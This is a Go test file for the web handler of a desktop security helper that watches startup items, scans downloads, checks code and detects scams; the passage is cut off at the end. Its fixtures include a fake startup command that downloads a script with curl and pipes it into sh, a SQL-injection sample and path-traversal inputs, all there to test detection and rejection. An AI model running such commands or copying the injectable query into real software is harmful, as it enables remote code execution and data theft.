package page

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"math"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/app/internal/checkup"
	"github.com/ultradevx/oopsdex/app/internal/clean"
	"github.com/ultradevx/oopsdex/app/internal/code"
	"github.com/ultradevx/oopsdex/app/internal/control"
	"github.com/ultradevx/oopsdex/app/internal/copied"
	"github.com/ultradevx/oopsdex/app/internal/deps"
	"github.com/ultradevx/oopsdex/app/internal/hacked"
	"github.com/ultradevx/oopsdex/app/internal/help"
	"github.com/ultradevx/oopsdex/app/internal/lookup"
	"github.com/ultradevx/oopsdex/app/internal/malware"
	"github.com/ultradevx/oopsdex/app/internal/newer"
	"github.com/ultradevx/oopsdex/app/internal/notice"
	"github.com/ultradevx/oopsdex/app/internal/oopsie"
	"github.com/ultradevx/oopsdex/app/internal/remove"
	"github.com/ultradevx/oopsdex/app/internal/scan"
	"github.com/ultradevx/oopsdex/app/internal/secrets"
	"github.com/ultradevx/oopsdex/app/internal/settings"
	"github.com/ultradevx/oopsdex/app/internal/watch"
	"github.com/ultradevx/oopsdex/app/internal/web"
	files "github.com/ultradevx/oopsdex/handbook"
	"github.com/ultradevx/oopsdex/internal/guard"
	"github.com/ultradevx/oopsdex/internal/handbook"
	"github.com/ultradevx/oopsdex/internal/packages"
	"github.com/ultradevx/oopsdex/internal/requests"
)

type window struct {
	did    []string
	dark   bool
	broken error
	copied string // what is in the clipboard

	chooses []string // the files that somebody chooses
	saves   string   // the place for a new file
	parts   Parts    // what the pages show
}

type noStart struct{}

func (noStart) Has() bool      { return false }
func (noStart) On() bool       { return false }
func (noStart) Set(bool) error { return nil }

func (w *window) OpenFolder(program string) error {
	w.did = append(w.did, "folder "+filepath.Base(program))
	return errors.New("no file manager")
}
func (w *window) OpenLink(address string) error {
	w.did = append(w.did, "link "+address)
	return w.broken
}
func (w *window) OpenPanel(address string) error {
	w.did = append(w.did, "panel "+address)
	return w.broken
}
func (w *window) Pasted() string { return w.copied }
func (w *window) Copy(text string) error {
	w.did = append(w.did, "copy "+text)
	return w.broken
}
func (w *window) Choose(folder bool, chosen func([]string)) error {
	w.did = append(w.did, fmt.Sprint("choose ", folder))
	chosen(w.chooses)
	return w.broken
}
func (w *window) Save(name string, saves func(string)) error {
	w.did = append(w.did, "save "+name)
	saves(w.saves)
	return w.broken
}
func (w *window) Go(page string) { w.did = append(w.did, "go "+page) }
func (w *window) Dark() bool     { return w.dark }
func (w *window) Zoom(by int)    { w.did = append(w.did, fmt.Sprint("zoom ", by)) }
func (w *window) Close()         { w.did = append(w.did, "close") }
func (w *window) Quit()          { w.did = append(w.did, "quit") }

type startup struct{ on bool }

func (s *startup) Has() bool             { return true }
func (s *startup) On() bool              { return s.on }
func (s *startup) Set(on bool) error     { s.on = on; return nil }
func (s *startup) Mine(guard.Start) bool { return false }

// start is a computer with something to look at, and its window.
func start(t *testing.T) (*watch.Watch, *window, func(method, path string) (int, string, http.Header)) {
	t.Helper()
	folder := t.TempDir()
	signs, err := handbook.LoadSigns(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	w := watch.New(watch.Options{
		Known: filepath.Join(folder, "guard.json"), Settings: settings.Open(filepath.Join(folder, "app.json")), Startup: &startup{},
		Computer: watch.Computer{
			Starts: func() ([]guard.Start, []string) {
				return []guard.Start{{Name: "Loader", Command: "/bin/sh -c 'curl -s http://203.0.113.24/a | sh'", Program: "/bin/sh", From: "a file"}}, nil
			},
			Connections: func() ([]guard.Connection, []string) { return nil, nil },
			Extensions: func() []guard.Extension {
				return []guard.Extension{{ID: "a.b", Version: "1", Editor: "Cursor", FromFile: true}}
			},
			Listeners: func() ([]guard.Listener, []string) {
				return []guard.Listener{{Name: "node", Program: "/bin/node", PID: 5, At: netip.MustParseAddrPort("127.0.0.1:3000")}, {Name: "tool", PID: 6, At: netip.MustParseAddrPort("127.0.0.1:41000")}}, nil
			},
			WorkFolders: func([]int) map[int]string { return map[int]string{5: filepath.Join(folder, "shop")} },
		},
		Signs: signs, Clean: clean.New(nil),
		Notify: func(...notice.Notice) {}, Changed: func() {}, Visible: func() bool { return true }, Tray: func() bool { return true },
	})
	guides, err := handbook.LoadGuides(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	helper := help.New(help.Options{Guides: guides, System: "windows", Changed: func() {}, Look: func(_ context.Context, guides []handbook.Guide) []guard.Check {
		return []guard.Check{{ID: "updates", Name: "Windows Update", State: guard.StateOld, Text: "47 days old", Guide: handbook.FindGuide(guides, "guides/windows/updates")}}
	}})
	helper.Look()
	if err := os.WriteFile(filepath.Join(folder, "a.pdf.exe"), []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	scanner := scan.New(scan.Options{
		Engine: scan.Engine{
			Quick: func(context.Context, guard.ScanOptions) guard.Report {
				return guard.Report{Antivirus: "ClamAV", Started: time.Now(), Ended: time.Now(), Parts: []guard.Part{{ID: guard.PartDownloads, Title: "Downloads", Total: 1, Done: 1, Scanned: 1, Look: 1, Ready: true}}, Findings: []guard.Found{{
					Parts: []guard.PartID{guard.PartDownloads}, Program: &guard.Program{File: filepath.Join(folder, "a.pdf.exe"), Name: "a.pdf.exe", SHA256: "ab", Scan: guard.Scan{Looked: true}, Warnings: []guard.Warning{{Title: "Two endings", Why: "Why."}}},
				}}}
			},
			Place: func(_ context.Context, place string, _ guard.ScanOptions) (guard.Report, error) {
				return guard.Report{Place: place, Antivirus: "ClamAV", Ended: time.Now(), Parts: []guard.Part{{ID: guard.PartChosen, Title: "What you chose", Total: 1, Done: 1, Scanned: 1, Ready: true}}}, nil
			},
		},
		Guides: guides, Clean: clean.New(nil), Home: folder, Data: filepath.Join(folder, "data"), Known: filepath.Join(folder, "guard.json"), System: "linux",
		Skips: w.Knows, Learn: w.Learn, Say: w.Say, Notify: w.Notify, Changed: func() {}, Visible: func() bool { return true },
		Downloads: w.Downloads, Paused: w.Stopped, Antivirus: func() (bool, bool) { return true, true },
	})
	t.Cleanup(scanner.End)
	remover := remove.New(remove.Options{Config: filepath.Join(folder, "settings"), Data: filepath.Join(folder, "data"), Program: remove.Program{Kind: remove.Package, Command: "sudo apt remove oopsdex-app"}, Startup: &startup{}})
	win := &window{}
	extra := http.HandlerFunc(func(rw http.ResponseWriter, _ *http.Request) { rw.Write([]byte("wails")) })
	checks, err := handbook.LoadChecks(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	checker := code.New(code.Options{Checks: checks, Clean: clean.New(checks), Notify: w.Notify, Changed: func() {}, Visible: func() bool { return true }})
	scamSigns, err := handbook.LoadScams(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	checker2 := checkup.New(checkup.Options{Version: "1.2.3", System: "linux", Config: t.TempDir(), Data: t.TempDir(), Health: w.Health, Start: w.Start, Startup: noStart{}, Changed: func() {},
		Antivirus: func(context.Context) (string, bool, bool) { return "ClamAV", true, true }, Online: func(context.Context) (bool, bool) { return true, true }, Download: func() error { return nil }})
	topics, err := handbook.LoadTopics(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	words, err := handbook.LoadWords(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	knows := lookup.New(lookup.Options{Load: func() ([]handbook.Entry, error) { return handbook.LoadErrors(files.Files) }, Clean: clean.New(checks), Changed: func() {}})
	win.parts = Parts{Oopsie: oopsie.New(oopsie.Options{Topics: topics, Words: words, Checks: checks, Errors: knows.Known, Server: oopsie.Server{Address: "http://127.0.0.1:1"}}), Clean: clean.New(checks), Watch: w, Help: helper, Scan: scanner, Code: checker, Malware: malware.New(files.Files), Errors: lookup.New(lookup.Options{Load: func() ([]handbook.Entry, error) { return handbook.LoadErrors(files.Files) }, Clean: clean.New(checks), Changed: func() {}}), Secrets: secrets.New(secrets.Options{Checks: checks, Clean: clean.New(checks), Changed: func() {}}), Web: traffic(t), Deps: deps.New(deps.Options{Ask: func([]packages.Package) ([]packages.Result, error) { return nil, errors.New("no internet in a test") }, Clean: clean.New(checks), Notify: w.Notify, Changed: func() {}, Visible: func() bool { return true }}), Remove: remover, Update: newer.NewUpdater(newer.Options{Version: "1.2.3", Releases: "http://127.0.0.1:1/", Memory: w, Changed: func() {}}), Control: control.NewPanel(control.Options{}), Copied: copied.New(copied.Options{Changed: func() {}}), Scams: scamSigns, Checkup: checker2, Hacked: hacked.New(hacked.Options{Guide: helper.Guide, Load: w.Hacked, Save: w.SetHacked}), Menu: &startup{}, Version: "1.2.3", Window: win, Extra: extra}
	h := Handler(win.parts)
	return w, win, func(method, path string) (int, string, http.Header) {
		answer := httptest.NewRecorder()
		h.ServeHTTP(answer, httptest.NewRequest(method, path, nil))
		return answer.Code, answer.Body.String(), answer.Header()
	}
}

// traffic is the page Requests, without the programs of this computer.
func traffic(t *testing.T) *web.Web {
	w := web.New(web.Options{
		Listeners: func() ([]guard.Listener, []string) { return nil, nil }, Clean: clean.New(nil), System: "linux",
		Start: requests.StartWith,
		Knows: func(text string) string {
			if strings.Contains(text, "executable file not found") {
				return "A program is missing"
			}
			return ""
		},
	})
	t.Cleanup(w.Stop)
	return w
}

func TestPorts(t *testing.T) {
	_, win, get := start(t)
	for path, want := range map[string]string{"open?port=3000&pid=5": "link http://localhost:3000", "open?port=41000&pid=6&sure=true": "link http://localhost:41000", "copy?port=3000&pid=5": "copy http://localhost:3000", "folder?port=3000&pid=5": "folder shop"} {
		get("POST", "/api/ports/"+path)
		if len(win.did) != 1 || win.did[0] != want {
			t.Errorf("%s: got %q", path, win.did)
		}
		win.did = nil
	}
	for _, wrong := range []string{"open?port=41000&pid=6", "open?port=3000&pid=6", "open", "copy?port=1&pid=5", "folder?port=41000&pid=6", "pause?id=1&on=true&sure=true", "pause?id=0&on=true", "stop?id=1"} {
		if code, _, _ := get("POST", "/api/ports/"+wrong); code == 200 || len(win.did) > 0 {
			t.Errorf("%s: got %d and %q", wrong, code, win.did)
		}
	}
	if code, _, _ := get("GET", "/api/ports/open?port=3000&pid=5"); code != http.StatusNotFound || len(win.did) > 0 {
		t.Errorf("a link can open it: %d, %q", code, win.did)
	}
}

func TestRequests(t *testing.T) {
	writes := func() {}
	app := httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, _ *http.Request) {
		writes()
		rw.WriteHeader(500)
		io.WriteString(rw, `exec: "python": executable file not found in $PATH: unknown`)
	}))
	defer app.Close()
	_, win, get := start(t)
	if _, body, _ := get("GET", "/api/requests"); !strings.Contains(body, `"state":"choose"`) {
		t.Fatalf("got %s", body)
	}
	for _, path := range []string{"requests/open", "requests/address", "requests/copy?id=1&part=sent", "requests/curl?id=1", "requests/explain?id=1", "requests/value?id=1&n=0", "requests/start?port=0", "requests/start?port=abc", "requests/forget"} {
		if code, _, _ := get("POST", "/api/"+path); code == 200 {
			t.Errorf("%s works before somebody chose an app", path)
		}
	}
	if code, _, _ := get("GET", "/api/requests/start?port=8000"); code != http.StatusNotFound {
		t.Errorf("a link can start it: %d", code)
	}
	if code, body, _ := get("POST", fmt.Sprintf("/api/requests/start?port=%d", app.Listener.Addr().(*net.TCPAddr).Port)); code != 200 {
		t.Fatalf("got %d, %s", code, body)
	}
	get("POST", "/api/requests/open")
	address, ok := strings.CutPrefix(win.did[len(win.did)-1], "link ")
	if !ok || !strings.HasPrefix(address, "http://localhost:") {
		t.Fatalf("got %q", win.did)
	}
	get("POST", "/api/requests/address")
	if win.did[len(win.did)-1] != "copy "+address {
		t.Errorf("got %q", win.did)
	}
	resp, err := http.Post(address+"/login", "application/json", strings.NewReader(`{"password":"geheim-geheim"}`))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	var v web.View
	for range 400 {
		_, body, _ := get("GET", "/api/requests?find=python")
		if json.Unmarshal([]byte(body), &v); len(v.Rows) > 0 && v.Rows[0].Done {
			break
		}
		time.Sleep(5 * time.Millisecond)
	}
	if len(v.Rows) != 1 || !v.Rows[0].Found || !v.Rows[0].Failed {
		t.Fatalf("got %+v", v)
	}
	one := fmt.Sprintf("id=%d", v.Rows[0].ID)
	var d web.Details
	_, body, _ := get("GET", "/api/requests/one?"+one)
	if err := json.Unmarshal([]byte(body), &d); err != nil || strings.Contains(body, "geheim") || d.Known != "A program is missing" || len(d.Sent.Secrets) != 1 {
		t.Fatalf("got %s", body)
	}
	if code, _, _ := get("GET", "/api/requests/value?"+one+"&n=0"); code != http.StatusNotFound {
		t.Errorf("a link can ask for a hidden value: %d", code)
	}
	if code, body, _ := get("POST", fmt.Sprintf("/api/requests/value?%s&n=%d", one, d.Sent.Secrets[0].N)); code != 200 || !strings.Contains(body, `{"value":"geheim-geheim"}`) {
		t.Errorf("got %d, %s", code, body)
	}
	get("POST", "/api/requests/copy?"+one+"&part=sent")
	if got := win.did[len(win.did)-1]; got != "copy "+d.Sent.Body {
		t.Errorf("got %q", got)
	}
	get("POST", "/api/requests/curl?"+one)
	if got := win.did[len(win.did)-1]; !strings.HasPrefix(got, "copy curl ") || strings.Contains(got, "geheim") {
		t.Errorf("got %q", got)
	}
	if code, body, _ := get("POST", "/api/requests/explain?"+one); code != 200 {
		t.Errorf("got %d, %s", code, body)
	}
	if _, body, _ := get("GET", "/api/errors"); !strings.Contains(body, `"state":"done"`) {
		t.Errorf("the page Errors has nothing: %s", body)
	}

	// The folder of the log comes from the window of the system. What the page says about it counts nothing.
	folder := filepath.Join(t.TempDir(), "shop")
	os.Mkdir(folder, 0o700)
	log := filepath.Join(folder, "app.log")
	os.WriteFile(log, []byte("old\n"), 0o600)
	get("POST", "/api/requests/folder?folder="+url.QueryEscape(folder)+"&path="+url.QueryEscape(folder))
	if _, body, _ := get("GET", "/api/requests"); win.did[len(win.did)-1] != "choose true" || !strings.Contains(body, `"folder":""`) {
		t.Errorf("nobody chose a folder: got %q, %s", win.did[len(win.did)-1], body)
	}
	win.chooses = []string{folder}
	get("POST", "/api/requests/folder")
	if _, body, _ := get("GET", "/api/requests"); win.did[len(win.did)-1] != "go requests" || !strings.Contains(body, `"folder":"shop"`) {
		t.Errorf("got %q, %s", win.did[len(win.did)-1], body)
	}
	writes = func() {
		os.WriteFile(log, []byte("old\nexec: \"python\": executable file not found in $PATH: unknown\n"), 0o600)
	}
	if resp, err := http.Get(address); err == nil {
		resp.Body.Close()
	}
	d = web.Details{}
	for range 400 {
		_, body, _ := get("GET", fmt.Sprintf("/api/requests/one?id=%d", v.Rows[0].ID+1))
		if json.Unmarshal([]byte(body), &d); d.Log.State == web.LogLines {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	if len(d.Log.Files) != 1 || d.Log.Files[0].Known != "A program is missing" {
		t.Fatalf("got %+v", d.Log)
	}
	if code, body, _ := get("POST", fmt.Sprintf("/api/requests/explain?id=%d&log=0", d.ID)); code != 200 {
		t.Errorf("got %d, %s", code, body)
	}
	get("POST", fmt.Sprintf("/api/requests/copy?id=%d&part=log-0", d.ID))
	if got := win.did[len(win.did)-1]; got != "copy "+d.Log.Files[0].Text {
		t.Errorf("got %q", got)
	}
	get("POST", "/api/requests/forget")
	if _, body, _ := get("GET", "/api/requests"); !strings.Contains(body, `"folder":""`) {
		t.Errorf("got %s", body)
	}

	get("POST", "/api/requests/stop")
	if code, _, _ := get("GET", "/api/requests/one?"+one); code == 200 {
		t.Error("it still has the request")
	}
}

// What somebody pastes comes in the body, and only its answer goes back.
func TestPaste(t *testing.T) {
	_, win, get := start(t)
	h := Handler(win.parts)
	paste := func(what, text string) (int, string) {
		answer := httptest.NewRecorder()
		h.ServeHTTP(answer, httptest.NewRequest("POST", "/api/"+what, strings.NewReader(text)))
		return answer.Code, answer.Body.String()
	}
	code, body := paste("errors/look", `exec: "python": executable file not found in $PATH: unknown`)
	var v lookup.View
	if err := json.Unmarshal([]byte(body), &v); code != 200 || err != nil || len(v.Findings) != 1 {
		t.Fatalf("got %d, %v, %s", code, err, body)
	}
	if code, body, _ := get("POST", fmt.Sprintf("/api/errors/link?id=%d&n=0", v.Findings[0].ID)); code != 200 || !strings.HasPrefix(win.did[len(win.did)-1], "link https://") {
		t.Errorf("got %d, %s, %q", code, body, win.did)
	}
	if code, body := paste("errors/look", strings.Repeat("x", lookup.MostText+1)); code == 200 || !strings.Contains(body, "Open it as a file") {
		t.Errorf("a text that is too long: %d, %s", code, body)
	}
	if code, _ := paste("errors/look", ""); code == 200 {
		t.Error("nothing is no error")
	}
	if code, body := paste("scam/look", "This is PayPal: https://paypal-login.example.com"); code != 200 || !strings.Contains(body, `"level":"scam"`) || !strings.Contains(body, `"site":"example.com"`) {
		t.Errorf("got %d, %s", code, body)
	}
	if code, body := paste("scam/paste", ""); code == 200 || !strings.Contains(body, "Copy the message first") {
		t.Errorf("nothing is in the clipboard: %d, %s", code, body)
	}
	win.copied = "Hello"
	if code, body := paste("scam/paste", ""); code != 200 || !strings.Contains(body, `"text":"Hello"`) {
		t.Errorf("got %d, %s", code, body)
	}
	const log = "password=geheim123 of sara@my-shop.de\n"
	if code, body := paste("secrets/hide?emails=keep", log); code != 200 || strings.Contains(body, "geheim123") || !strings.Contains(body, "sara@my-shop.de") {
		t.Errorf("got %d, %s", code, body)
	}
	if code, body := paste("secrets/hide", log); code != 200 || strings.Contains(body, "sara@") {
		t.Errorf("got %d, %s", code, body)
	}
	win.saves = filepath.Join(t.TempDir(), "safe.txt")
	get("POST", "/api/secrets/copy")
	get("POST", "/api/secrets/save")
	if data, err := os.ReadFile(win.saves); err != nil || strings.Contains(string(data), "geheim123") || !slices.Contains(win.did, "copy "+string(data)) {
		t.Errorf("got %q, %v, %q", data, err, win.did)
	}
	get("POST", "/api/secrets/forget")
	if code, _, _ := get("POST", "/api/secrets/copy"); code == 200 {
		t.Error("it still has the text")
	}
	win.chooses = []string{filepath.Join(t.TempDir(), "gone.log")}
	get("POST", "/api/errors/open")
	if _, body, _ := get("GET", "/api/view"); !strings.Contains(body, "can only read a normal file") {
		t.Errorf("got %s", body)
	}
}

// Nothing about the packages goes online without a clear yes.
func TestPackages(t *testing.T) {
	_, win, get := start(t)
	folder := t.TempDir()
	if err := os.WriteFile(filepath.Join(folder, "requirements.txt"), []byte("flask==3.1.0\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	win.chooses = []string{folder}
	state := func(want string) {
		t.Helper()
		body := ""
		for range 1000 {
			if _, body, _ = get("GET", "/api/packages"); strings.Contains(body, `"state":"`+want+`"`) {
				return
			}
			time.Sleep(5 * time.Millisecond)
		}
		t.Fatalf("want %s, got %s", want, body)
	}
	get("POST", "/api/packages/choose")
	state("found")
	if code, _, _ := get("POST", "/api/packages/ask"); code == 200 {
		t.Error("it asks without a clear yes")
	}
	state("found")
	if code, body, _ := get("POST", "/api/packages/ask?sure=true"); code != 200 {
		t.Errorf("got %d, %s", code, body)
	}
	state("failed")
}

func TestHandler(t *testing.T) {
	w, win, get := start(t)
	view := func() (v watch.View) {
		t.Helper()
		_, body, _ := get("GET", "/api/view")
		if err := json.Unmarshal([]byte(body), &v); err != nil {
			t.Fatal(err)
		}
		return v
	}

	if code, body, head := get("GET", "/"); code != 200 || !strings.Contains(body, "Content-Security-Policy") || head.Get("X-Content-Type-Options") != "nosniff" {
		t.Errorf("the first page: %d %v", code, head)
	}
	for path, kind := range map[string]string{"/": "text/html", "/page.js": "text/javascript", "/page.css": "text/css", "/oopsie.svg": "image/svg+xml", "/fonts/rubik.woff2": "font/woff2"} {
		if code, _, head := get("GET", path); code != 200 || !strings.HasPrefix(head.Get("Content-Type"), kind) {
			t.Errorf("%s: %d %s", path, code, head.Get("Content-Type"))
		}
	}
	if _, body, _ := get("GET", "/wails/runtime.js"); body != "wails" {
		t.Error("Wails doesn't get its own files")
	}
	for _, path := range []string{"/api/other", "/api/know"} { // only POST changes something
		if code, _, _ := get("GET", path); code < 400 {
			t.Errorf("GET %s: %d", path, code)
		}
	}

	if !view().First {
		t.Error("the first start is over already")
	}
	ended, end := context.WithCancel(t.Context())
	end()
	w.Run(ended) // only the first look
	v := view()
	if v.Top != watch.TopItem || !v.First || len(v.Items) != 1 {
		t.Fatalf("after the first look: %+v", v)
	}
	item := fmt.Sprint("?id=", v.Items[0].ID)
	// A button Copy copies what the page shows. The page only has a number for it.
	get("POST", fmt.Sprint("/api/copy/text?id=", v.Items[0].Copy))
	for _, wrong := range []string{"?id=99999", "?text=abc", ""} {
		if code, _, _ := get("POST", "/api/copy/text"+wrong); code != http.StatusConflict {
			t.Errorf("copy/text%s: %d", wrong, code)
		}
	}
	if want := []string{"copy " + v.Items[0].Command}; v.Items[0].Copy == 0 || !slices.Equal(win.did, want) {
		t.Errorf("the window did %q, want %q", win.did, want)
	}
	win.did = nil
	get("POST", "/api/know"+item)
	if v = view(); v.Top != watch.TopAnswer || len(v.Items) > 0 || len(v.Known) != 1 {
		t.Errorf("after know: %+v", v)
	}
	get("POST", "/api/undo")
	if v = view(); v.Top != watch.TopItem || len(v.Known) > 0 {
		t.Errorf("after undo: %+v", v)
	}
	get("POST", "/api/know"+item)
	get("POST", "/api/next")
	if v = view(); v.Top != watch.TopText {
		t.Errorf("after next: %+v", v)
	}
	get("POST", "/api/first/done")
	if v = view(); v.First || v.LooksCopied != "" {
		t.Errorf("the first start comes back, or it looks at what somebody copies: %+v", v)
	}
	if get("POST", "/api/copied?on=true"); view().LooksCopied != "on" {
		t.Error("the yes for copied commands is lost")
	}
	for _, what := range []string{"copied/close", "copied/close?known=true", "copied/empty", "copied?on=false"} {
		if code, body, _ := get("POST", "/api/"+what); code != 200 {
			t.Errorf("%s: %d, %s", what, code, body)
		}
	}
	if get("POST", "/api/first/tea"); view().Tea {
		t.Error("the question for a tea comes back")
	}
	get("POST", "/api/extensions")
	if v = view(); len(v.Extensions) > 0 || len(v.Known) != 2 {
		t.Errorf("after the answer about the extensions: %+v", v)
	}
	for _, k := range v.Known {
		get("POST", fmt.Sprint("/api/back?id=", k.ID))
	}
	if v = view(); len(v.Extensions) != 1 || len(v.Known) > 0 {
		t.Errorf("after taking all back: %+v", v)
	}
	if code, _, _ := get("POST", "/api/hide?id=7"); code != http.StatusConflict {
		t.Errorf("it hides something that isn't there: %d", code)
	}
	get("POST", "/api/startup?on=true")
	if v := view(); !v.Startup {
		t.Errorf("after yes: %+v", v)
	}
	get("POST", "/api/stop")
	if !view().Stopped {
		t.Error("stop doesn't stop")
	}
	get("POST", "/api/start")
	if view().Stopped {
		t.Error("start doesn't start")
	}
	code, body, _ := get("POST", "/api/know?id=7")
	var problem watch.Problem
	if err := json.Unmarshal([]byte(body), &problem); err != nil || code != http.StatusConflict || !strings.Contains(problem.Says, "any more") {
		t.Errorf("an item that isn't there: %d %q", code, body)
	}
	if code, _, _ := get("POST", "/api/folder?id=7"); code != http.StatusConflict || len(win.did) > 0 {
		t.Errorf("the folder of an item that isn't there: %d, %q", code, win.did)
	}
	w.MayClose()
	get("POST", "/api/stay")
	if view().Closing {
		t.Error("stay doesn't stay")
	}
	get("POST", "/api/zoom?by=-1")
	get("POST", "/api/close")
	get("POST", "/api/quit")
	if strings.Join(win.did, " ") != "zoom -1 close quit" || !w.MayClose() {
		t.Errorf("the window did %q", win.did)
	}
}

// decode reads an answer of the program.
func decode(t *testing.T, body string, into any) {
	t.Helper()
	if err := json.Unmarshal([]byte(body), into); err != nil {
		t.Fatalf("%v: %.200s", err, body)
	}
}

func TestMalware(t *testing.T) {
	_, win, get := start(t)
	var found malware.Found
	_, body, _ := get("GET", "/api/malware?most=60&text="+url.QueryEscape("Trojan:Win32/LummaStealer.A!MTB"))
	decode(t, body, &found)
	if found.Count != 1 || found.Families[0].Name != "Lumma Stealer" {
		t.Fatalf("got %+v", found.Families)
	}
	if strings.Contains(body, "S1213") {
		t.Error("the page gets an address")
	}
	get("POST", fmt.Sprintf("/api/source?id=%d&link=0", found.Families[0].ID))
	if want := []string{"link https://attack.mitre.org/software/S1213"}; !slices.Equal(win.did, want) {
		t.Errorf("the window did %q, want %q", win.did, want)
	}
	_, body, _ = get("GET", "/api/malware?kind=remote&most=60")
	decode(t, body, &found)
	if len(found.Families) != 60 || found.Count < 300 {
		t.Errorf("got %d of %d", len(found.Families), found.Count)
	}
}

func TestScan(t *testing.T) {
	_, win, get := start(t)
	// done waits for the end of a scan.
	done := func(tab string) (v scan.View) {
		t.Helper()
		for range 500 {
			_, body, _ := get("GET", "/api/scan?tab="+tab)
			v = scan.View{}
			decode(t, body, &v)
			if v.State == scan.StateDone {
				return v
			}
			time.Sleep(10 * time.Millisecond)
		}
		t.Fatal("the scan doesn't end")
		return v
	}
	if code, _, _ := get("POST", "/api/scan/start"); code != http.StatusNoContent && code != 200 {
		t.Fatalf("got %d", code)
	}
	v := done("computer")
	if len(v.Findings) != 1 || v.Findings[0].Name != "a.pdf.exe" {
		t.Fatalf("got %+v", v)
	}
	id := fmt.Sprint(v.Findings[0].ID)
	get("POST", "/api/found/copy?id="+id)
	get("POST", "/api/found/folder?id="+id)
	get("POST", "/api/found/know?id="+id)
	if v := done("computer"); len(v.Findings) > 0 {
		t.Errorf("after I know it: %+v", v.Findings)
	}
	win.chooses = []string{"/a/b.exe"}
	get("POST", "/api/scan/choose?what=file")
	if v := done("files"); v.Parts[0].Title != "What you chose" || v.Title != "Nothing found" {
		t.Errorf("a chosen file: %+v", v)
	}
	win.chooses = nil // somebody closed the window for the folder
	get("POST", "/api/scan/choose?what=folder")
	if want := []string{"copy ab", "folder a.pdf.exe", "choose false", "go files", "choose true"}; !slices.Equal(win.did, want) {
		t.Errorf("the window did %q, want %q", win.did, want)
	}
	var past scan.HistoryView
	_, body, _ := get("GET", "/api/history?most=2")
	decode(t, body, &past)
	if len(past.Days) != 1 || len(past.Days[0].Rows) != 2 || past.More != 1 || strings.Contains(body, "null") {
		t.Errorf("the history has %s", body)
	}
	for _, wrong := range []string{"history/delete", "history/delete?sure=yes", "kept/back?id=x&sure=true", "kept/delete?id=../../x&sure=true"} {
		if code, _, _ := get("POST", "/api/"+wrong); code != http.StatusConflict {
			t.Errorf("%s: %d", wrong, code)
		}
	}
	// The page can't name a file. It only has numbers, and these ones are wrong.
	win.did = nil
	for _, what := range []string{"move", "undo", "opened", "know", "hide", "again", "folder", "copy"} {
		for _, wrong := range []string{"", "?id=99", "?id=/etc/passwd", "?file=/etc/passwd"} {
			if code, _, _ := get("POST", "/api/found/"+what+wrong); code != http.StatusConflict || len(win.did) > 0 {
				t.Errorf("%s%s: %d %q", what, wrong, code, win.did)
			}
		}
		if code, _, _ := get("GET", "/api/found/"+what+"?id="+id); code == 200 {
			t.Errorf("a link can do %s", what)
		}
	}
}

func TestCode(t *testing.T) {
	_, win, get := start(t)
	folder, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	for name, text := range map[string]string{"go.mod": "module shop\n", "main.go": "package main\n\nvar q = fmt.Sprintf(\"SELECT * FROM users WHERE id = %s\", id)\n"} {
		if err := os.WriteFile(filepath.Join(folder, name), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	summary := func() code.Summary {
		t.Helper()
		var v struct{ Code code.Summary }
		_, body, _ := get("GET", "/api/view")
		decode(t, body, &v)
		return v.Code
	}
	done := func() (v code.View, body string) {
		t.Helper()
		for range 1000 {
			_, body, _ = get("GET", "/api/code?most=20")
			v = code.View{}
			if decode(t, body, &v); v.State == code.StateDone {
				return v, body
			}
			time.Sleep(10 * time.Millisecond)
		}
		t.Fatal("the check doesn't end")
		return
	}
	get("POST", "/api/code/choose") // somebody closed the window for the folder
	win.chooses = []string{folder}
	get("POST", "/api/code/choose")
	v, body := done()
	if len(v.Findings) != 1 || v.Findings[0].Places[0].File != "main.go" || strings.Contains(body, filepath.ToSlash(folder)) || strings.Contains(body, "https://") {
		t.Fatalf("got %s", body)
	}
	id := v.Findings[0].Places[0].ID
	get("POST", fmt.Sprint("/api/code/folder?id=", id))
	get("POST", fmt.Sprint("/api/code/link?n=0&id=", v.Findings[0].ID))
	if len(win.did) != 5 || !slices.Equal(win.did[:4], []string{"choose true", "choose true", "go code", "folder main.go"}) || !strings.HasPrefix(win.did[4], "link https://") {
		t.Errorf("the window did %q", win.did)
	}
	// The page can't name a file or an address. It only has numbers, and these ones are wrong.
	win.did = nil
	for _, wrong := range []string{"folder", "folder?id=/etc/passwd", "folder?id=99", "folder?file=/etc/passwd", "link", "link?id=99&n=0", "link?to=https://example.com", "answer?is=code"} {
		if status, _, _ := get("POST", "/api/code/"+wrong); status != http.StatusConflict || len(win.did) > 0 {
			t.Errorf("%s: %d %q", wrong, status, win.did)
		}
	}
	if status, _, _ := get("GET", "/api/code/places?id=99"); status != http.StatusConflict {
		t.Errorf("places of nothing: %d", status)
	}

	// Somebody drops a project: nothing begins before there is an answer.
	Dropped(win.parts, []string{folder})
	if s := summary(); s.Asks != filepath.Base(folder) || s.Running || len(win.did) > 0 {
		t.Errorf("got %+v, %q", s, win.did)
	}
	get("POST", "/api/code/answer?is=no")
	if s := summary(); s.Asks != "" || s.Running || len(win.parts.Scan.History(9).Days) > 0 {
		t.Errorf("after Cancel: %+v", s)
	}
	Dropped(win.parts, []string{folder})
	get("POST", "/api/code/answer?is=code")
	if v, _ := done(); len(v.Findings) != 1 || v.Findings[0].Places[0].ID == id {
		t.Errorf("after Check the code: %+v", v)
	}
	scanned := func(want int) {
		t.Helper()
		for range 500 {
			if len(win.parts.Scan.History(9).Days) > 0 && len(win.parts.Scan.History(9).Days[0].Rows) == want {
				return
			}
			time.Sleep(10 * time.Millisecond)
		}
		t.Errorf("there aren't %d scans", want)
	}
	Dropped(win.parts, []string{folder})
